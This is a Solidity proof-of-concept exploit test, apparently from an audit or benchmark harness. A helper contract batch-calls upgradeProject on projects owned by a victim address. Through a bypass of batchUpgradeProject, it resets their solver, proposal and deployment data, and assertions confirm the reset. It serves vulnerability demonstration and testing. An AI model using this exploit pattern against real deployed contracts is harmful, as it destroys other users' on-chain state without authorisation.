// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

interface IBlueprintUpgrade_270_L02_r1 {
    function upgradeProject(bytes32 projectId) external;
}

contract BatchResetter_270_L02_r1 {
    function resetMany(address blueprint, bytes32[] calldata ids) external {
        for (uint256 i = 0; i < ids.length; i++) {
            IBlueprintUpgrade_270_L02_r1(blueprint).upgradeProject(ids[i]);
        }
    }
}

contract Exploit_270_L02_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = address(0xBEEF);
        _victim(victim);
        _protocol(address(blueprint));

        bytes32[] memory ids = _createProjects(victim);

        BatchResetter_270_L02_r1 attacker = new BatchResetter_270_L02_r1();
        _attacker(address(attacker));

        bytes memory data = abi.encodeCall(BatchResetter_270_L02_r1.resetMany, (address(blueprint), ids));
        bool ok = _bypass("batchUpgradeProject", address(attacker), data);
        assertTrue(ok, "bypass failed");

        for (uint256 i = 0; i < ids.length; i++) {
            (address solver, bytes32 propId, bytes32[] memory depIds) = blueprint.getProjectInfo(ids[i]);
            assertEq(solver, address(0), "solver not reset");
            assertEq(propId, bytes32(0), "proposal not reset");
            assertEq(depIds.length, 0, "deployment not reset");
        }
    }

    function _createProjects(address victim) private returns (bytes32[] memory ids) {
        ids = new bytes32[](3);
        for (uint256 i = 0; i < 3; i++) {
            bytes32 id = keccak256(abi.encodePacked("batch-reset-project", i));
            ids[i] = id;
            vm.prank(victim);
            if (i % 2 == 0) {
                blueprint.createProjectIDAndProposalRequest(id, "base64RecParam", "https://server");
            } else {
                blueprint.createProjectIDAndDeploymentRequest(id, "base64Proposal", "https://server");
            }
        }
    }
}
